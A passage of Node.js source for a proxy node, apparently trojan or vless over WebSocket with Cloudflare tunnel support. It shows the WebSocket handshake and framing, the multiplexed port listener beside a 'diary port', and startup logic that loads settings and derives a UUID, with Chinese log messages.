    if (!key) { socket.destroy(); return; }
    var accept = cryptoMod.createHash("sha1")
      .update(key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").digest("base64");
    var proto = req.headers["sec-websocket-protocol"];
    var lines = [
      "HTTP/1.1 101 Switching Protocols", "Upgrade: websocket", "Connection: Upgrade",
      "Sec-WebSocket-Accept: " + accept,
    ];
    if (proto) lines.push("Sec-WebSocket-Protocol: " + proto);
    socket.write(lines.join("\r\n") + "\r\n\r\n");
    var session = proxySession(kind, function (b) {
      try { socket.write(wsFrame(2, b)); } catch (e) {}
    }, function () { try { socket.destroy(); } catch (e) {} });
    var feed = wsParser(function (msg) { session.feed(msg); }, function (pl) {
      try { socket.write(wsFrame(10, pl.slice(0, 125))); } catch (e) {}
    }, function () { session.close(); });
    socket.on("data", feed);
    socket.on("close", function () { session.close(); });
    socket.on("error", function () { session.close(); });
    if (head && head.length) feed(head);
    if (proto) {
      try {
        var early = Buffer.from(String(proto).replace(/-/g, "+").replace(/_/g, "/"), "base64");
        if (early.length) session.feed(early);
      } catch (e) {}
    }
  });
  server.on("error", function (e) { pxLog("端口分流错误 " + e.message); });
  server.listen(PX.muxPort, function () {
    pxLog("端口分流监听中 端口=" + PX.muxPort + " 日记端口=" + PX.diaryPort + " 节点=" + (pxState.running ? "开" : "关"));
    pxWriteAccess();
    pxPrintBlog();
  });
  return server;
}

// ---------- 启动 ----------
(function initProxy() {
  var saved = pxLoadSettings() || {};
  if (saved.type === "trojan" || saved.type === "vless") pxState.type = saved.type;
  if (saved.publicHost && !PX.publicHost) PX.publicHost = saved.publicHost;
  if (!PX.modeEnv && pxNormMode(saved.mode)) pxState.mode = pxNormMode(saved.mode);
  if (saved.fixedHost && !pxState.fixedHost) pxState.fixedHost = pxNormHost(saved.fixedHost);
  function ready() {
    pxState.uuid = process.env.PROXY_UUID || saved.uuid || uuidFromSeed("proxy:" + (NZ.uuid || "default"));
    pxState.nodeId = cryptoMod.createHash("sha256").update("gateway:" + pxState.uuid).digest("hex").slice(0, 16);
    pxState.running = PX.proxyOn;
    pxState.publicIP = nzState.publicIP || "";
    if (!pxState.publicIP) fetchPublicIP(function (ip) { pxState.publicIP = ip; pxWriteAccess(); if (ip) pxPrintBlog(); });
    startMux();
    pxSaveSettings();
    if (pxState.running && pxState.mode === "tunnel")
      pxStartTunnel(function (err) { if (err) pxLog("临时隧道自动启动失败：" + err.message); });
    if (pxState.running && pxState.mode === "fixed") {
      if (pxState.fixedToken && pxState.fixedHost)
        pxStartFixedTunnel(function (err) { if (err) pxLog("固定隧道自动启动失败：" + err.message); });
      else {
        pxState.running = false;
        pxLog("固定隧道未配置：请设置 CF_TUNNEL_TOKEN 和 CF_TUNNEL_HOST，或在面板填写；节点未启动、未生成链接");
      }
    }
  }
  var tries = 0;
  (function waitUuid() {
    if (NZ.uuid || process.env.PROXY_UUID || saved.uuid || ++tries > 40) return ready();
    setTimeout(waitUuid, 250);
  })();
})();
